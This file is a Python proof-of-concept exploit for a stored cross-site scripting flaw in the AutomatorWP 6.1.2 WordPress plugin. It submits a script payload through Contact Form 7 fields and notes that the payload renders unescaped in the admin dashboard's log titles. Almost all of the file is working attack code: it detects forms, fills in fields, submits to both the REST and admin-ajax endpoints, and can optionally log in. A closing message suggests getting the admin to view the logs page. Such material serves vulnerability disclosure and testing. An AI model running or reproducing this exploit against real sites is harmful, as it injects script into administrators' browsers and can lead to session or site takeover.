#!/usr/bin/env python3
"""
AutomatorWP 6.1.2 - Stored XSS via Contact Form 7 field -> log title.

Usage:
    python3 poc.py --url=http://target/contact-page/
    python3 poc.py --url=http://target/contact-page/ --field=your-name
    python3 poc.py --url=http://target/contact-page/ --payload='<svg onload=alert(1)>'

The target page must contain a Contact Form 7 form. The script submits the
payload to the form's CF7 REST endpoint (falling back to admin-ajax.php).

Authorized security testing only.
"""

import argparse
import json
import re
import sys
import uuid
from html.parser import HTMLParser
from urllib.parse import urljoin, urlparse

try:
    import requests
except ImportError:
    sys.exit("[-] Missing dependency: pip install requests")


DEFAULT_PAYLOAD = '<img src=x onerror=alert(document.domain)>'


class CF7FormParser(HTMLParser):
    """Collect forms and their fields from a rendered CF7 page."""

    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.forms = []
        self.current = None
        self.textarea = None
        self.select = None
        self.option = None

    def handle_starttag(self, tag, attrs):
        attrs = {k.lower(): (v if v is not None else "") for k, v in attrs}

        if tag == "form":
            self.current = {"attrs": attrs, "fields": []}
            self.forms.append(self.current)
            return

        if self.current is None:
            return

        if tag in ("input", "textarea", "select", "button"):
            field_type = attrs.get("type", "").lower()
            if tag == "textarea":
                field_type = "textarea"
            elif tag == "select":
                field_type = "select"
            elif tag == "button":
                field_type = attrs.get("type", "submit").lower()

            field = {
                "tag": tag,
                "type": field_type,
                "name": attrs.get("name", ""),
                "value": attrs.get("value", ""),
                "required": "required" in attrs,
                "checked": "checked" in attrs,
                "selected": "selected" in attrs,
                "options": [],
                "text": "",
            }
            self.current["fields"].append(field)

            if tag == "textarea":
                self.textarea = field
            elif tag == "select":
                self.select = field
        elif tag == "option" and self.select is not None:
            self.option = {
                "value": attrs.get("value", ""),
                "selected": "selected" in attrs,
                "text": "",
            }
            self.select["options"].append(self.option)

    def handle_data(self, data):
        if self.textarea is not None:
            self.textarea["text"] += data
        if self.option is not None:
            self.option["text"] += data

    def handle_endtag(self, tag):
        if tag == "form":
            self.current = None
        elif tag == "textarea":
            self.textarea = None
        elif tag == "select":
            self.select = None
        elif tag == "option":
            self.option = None


def parse_forms(html):
    parser = CF7FormParser()
    parser.feed(html)
    return parser.forms


def get_attr(fields, name):
    for field in fields:
        if field["name"] == name:
            return field["value"]
    return None


def find_cf7_form(forms, wanted_form_id=None):
    candidates = []
    for form in forms:
        form_id = get_attr(form["fields"], "_wpcf7")
        if form_id is None:
            continue
        if wanted_form_id is not None and str(form_id) != str(wanted_form_id):
            continue
        candidates.append((form_id, form))
    return candidates[0] if candidates else (None, None)


def choose_injection_field(fields, requested=None):
    text_fields = [
        f for f in fields
        if f["tag"] in ("input", "textarea")
        and f["type"] not in ("hidden", "submit", "button", "file", "image", "reset")
        and f["name"]
    ]

    if requested:
        for field in text_fields:
            if field["name"] == requested:
                return field
        return None

    preferred = ("your-name", "name", "your-message", "message", "comment")
    for candidate in preferred:
        for field in text_fields:
            if field["name"] == candidate:
                return field

    for field in text_fields:
        if field["type"] not in ("email", "url", "tel", "number", "date"):
            return field

    return text_fields[0] if text_fields else None


def default_value_for(field, injection_field, payload, email):
    name = field["name"]
    field_type = field["type"]

    if field_type == "hidden":
        return field["value"]

    if field is injection_field:
        return payload

    if field_type == "email":
        return email

    if field_type == "url":
        return "http://example.com/"

    if field_type == "number":
        return "1"

    if field_type in ("date", "datetime-local", "month", "week", "time"):
        return "2026-01-01"

    if field_type == "tel":
        return "1234567890"

    if field_type == "checkbox":
        return field["value"] or "1" if field["checked"] or field["required"] else None

    if field_type == "radio":
        return field["value"] or "1"

    if field_type == "select":
        options = field["options"]
        for option in options:
            if option["selected"]:
                return option["value"] or option["text"]
        for option in options:
            value = option["value"] or option["text"]
            if value:
                return value
        return ""

    if field_type == "textarea":
        return field["text"].strip() or "test"

    return field["value"] or "test"


def build_form_data(fields, injection_field, payload, email):
    data = {}
    for field in fields:
        name = field["name"]
        if not name:
            continue
        if field["tag"] == "button" or field["type"] in ("submit", "button", "reset", "image", "file"):
            continue
        value = default_value_for(field, injection_field, payload, email)
        if value is not None:
            data[name] = value
    return data


def find_rest_root(html, page_url):
    match = re.search(
        r'<link[^>]+rel=["\']https://api\.w\.org/["\'][^>]+href=["\']([^"\']+)',
        html,
        re.I,
    )
    if match:
        return urljoin(page_url, match.group(1))

    # Fallback: derive /wp-json/ from the page path.
    parsed = urlparse(page_url)
    path = parsed.path
    for marker in ("/wp-content/", "/wp-admin/", "/wp-includes/"):
        if marker in path:
            path = path.split(marker)[0] + "/"
            break
    else:
        if not path.endswith("/"):
            path = path.rsplit("/", 1)[0] + "/"
    return f"{parsed.scheme}://{parsed.netloc}{path}wp-json/"


def find_ajax_url(html, page_url, rest_root):
    match = re.search(r'var\s+ajaxurl\s*=\s*["\']([^"\']+)["\']', html)
    if match:
        return urljoin(page_url, match.group(1))

    parsed = urlparse(rest_root)
    path = parsed.path
    if "/wp-json" in path:
        path = path.split("/wp-json")[0].rstrip("/") + "/wp-admin/admin-ajax.php"
    else:
        path = "/wp-admin/admin-ajax.php"
    return f"{parsed.scheme}://{parsed.netloc}{path}"


def login(session, base_url, username, password):
    login_url = urljoin(base_url, "wp-login.php")
    response = session.get(login_url, timeout=20)
    response.raise_for_status()

    data = {
        "log": username,
        "pwd": password,
        "wp-submit": "Log In",
        "redirect_to": urljoin(base_url, "wp-admin/"),
        "testcookie": "1",
    }
    response = session.post(login_url, data=data, timeout=20, allow_redirects=True)
    response.raise_for_status()

    if "wordpress_logged_in" not in session.cookies.get_dict():
        print("[!] Login did not produce a WordPress auth cookie; continuing unauthenticated.")
        return False
    return True


def post_multipart(url, data, page_url, session, timeout):
    # CF7 expects multipart/form-data. files={name: (None, value)} does that.
    files = {key: (None, str(value)) for key, value in data.items()}
    headers = {
        "Accept": "application/json, */*;q=0.1",
        "Referer": page_url,
        "User-Agent": "Mozilla/5.0 (AutomatorWP-XSS-PoC)",
    }
    response = session.post(url, files=files, headers=headers, timeout=timeout)
    return response


def parse_response(response):
    try:
        body = response.json()
    except ValueError:
        return None
    return body


def submit_cf7_rest(session, rest_root, form_id, data, page_url, timeout):
    endpoint = rest_root.rstrip("/") + f"/contact-form-7/v1/contact-forms/{form_id}/feedback"
    response = post_multipart(endpoint, data, page_url, session, timeout)
    return endpoint, response


def submit_cf7_ajax(session, ajax_url, data, page_url, timeout):
    payload = {"action": "wpcf7_submit", **data}
    headers = {
        "Accept": "application/json, */*;q=0.1",
        "Referer": page_url,
        "User-Agent": "Mozilla/5.0 (AutomatorWP-XSS-PoC)",
    }
    response = session.post(ajax_url, data=payload, headers=headers, timeout=timeout)
    return ajax_url, response


def main():
    parser = argparse.ArgumentParser(
        description="Submit an XSS payload through a Contact Form 7 form protected by AutomatorWP log-title tag replacement."
    )
    parser.add_argument("--url", required=True, help="URL of the page containing the CF7 form")
    parser.add_argument("--field", help="Form field name used in the AutomatorWP tag (default: auto-detect)")
    parser.add_argument("--payload", default=DEFAULT_PAYLOAD, help="XSS payload (default: <img src=x onerror=alert(document.domain)>)")
    parser.add_argument("--email", help="Email value for required email fields (default: random attacker address)")
    parser.add_argument("--form-id", help="CF7 form ID if the page contains multiple forms")
    parser.add_argument("--username", help="Optional WordPress username for an authenticated automation")
    parser.add_argument("--password", help="Optional WordPress password for an authenticated automation")
    parser.add_argument("--rest-url", help="Explicit WordPress REST root, e.g. https://target/wp-json/")
    parser.add_argument("--timeout", type=int, default=30, help="HTTP timeout in seconds (default: 30)")
    parser.add_argument("--insecure", action="store_true", help="Disable TLS certificate verification")
    parser.add_argument("--dry-run", action="store_true", help="Print the request without sending it")
    args = parser.parse_args()

    if args.insecure:
        requests.packages.urllib3.disable_warnings()

    email = args.email or f"attacker+{uuid.uuid4().hex[:10]}@example.com"

    session = requests.Session()
    session.verify = not args.insecure

    if args.username:
        base_url = f"{urlparse(args.url).scheme}://{urlparse(args.url).netloc}"
        print(f"[*] Logging in as {args.username} ...")
        login(session, base_url, args.username, args.password or "")

    print(f"[*] Fetching {args.url}")
    response = session.get(args.url, timeout=args.timeout, headers={"User-Agent": "Mozilla/5.0 (AutomatorWP-XSS-PoC)"})
    response.raise_for_status()
    html = response.text

    forms = parse_forms(html)
    form_id, form = find_cf7_form(forms, args.form_id)
    if form is None:
        sys.exit("[-] No Contact Form 7 form found on the page (missing hidden _wpcf7 field).")

    injection_field = choose_injection_field(form["fields"], args.field)
    if injection_field is None:
        sys.exit(f"[-] Could not find the requested field {args.field!r} or any suitable text field.")

    data = build_form_data(form["fields"], injection_field, args.payload, email)

    rest_root = args.rest_url or find_rest_root(html, args.url)
    ajax_url = find_ajax_url(html, args.url, rest_root)

    print(f"[*] CF7 form ID      : {form_id}")
    print(f"[*] Injection field  : {injection_field['name']} ({injection_field['type']})")
    print(f"[*] Payload          : {args.payload}")
    print(f"[*] Email            : {email}")
    print(f"[*] REST root        : {rest_root}")
    print(f"[*] AJAX fallback    : {ajax_url}")

    if args.dry_run:
        print("[*] Dry run; form data:")
        print(json.dumps(data, indent=2))
        return

    print("[*] Submitting to CF7 REST endpoint ...")
    endpoint, response = submit_cf7_rest(session, rest_root, form_id, data, args.url, args.timeout)

    body = parse_response(response)
    if response.status_code == 404 or body is None:
        print(f"[!] REST returned HTTP {response.status_code}; trying admin-ajax.php ...")
        endpoint, response = submit_cf7_ajax(session, ajax_url, data, args.url, args.timeout)
        body = parse_response(response)

    print(f"[*] Endpoint         : {endpoint}")
    print(f"[*] HTTP status      : {response.status_code}")

    if body is None:
        print("[-] Response was not JSON:")
        print(response.text[:1000])
        sys.exit(1)

    print(f"[*] CF7 status       : {body.get('status', 'unknown')}")
    print(f"[*] CF7 message      : {body.get('message', '')}")

    status = body.get("status")
    if status in ("mail_sent", "mail_failed"):
        print("[+] CF7 accepted the submission. AutomatorWP should have logged the trigger/action.")
        print("[+] Ask the admin to open AutomatorWP -> Dashboard -> Latest Logs.")
        print("[+] The payload is rendered unescaped in the dashboard log title.")
    elif status == "validation_failed":
        print("[!] Validation failed. Adjust --field/--email or fill the required fields.")
        print(json.dumps(body.get("invalid_fields", []), indent=2))
        sys.exit(2)
    elif status == "spam":
        print("[-] CF7 marked the submission as spam.")
        sys.exit(3)
    else:
        print("[!] Unexpected status; inspect the response above.")
        sys.exit(4)


if __name__ == "__main__":
    main()
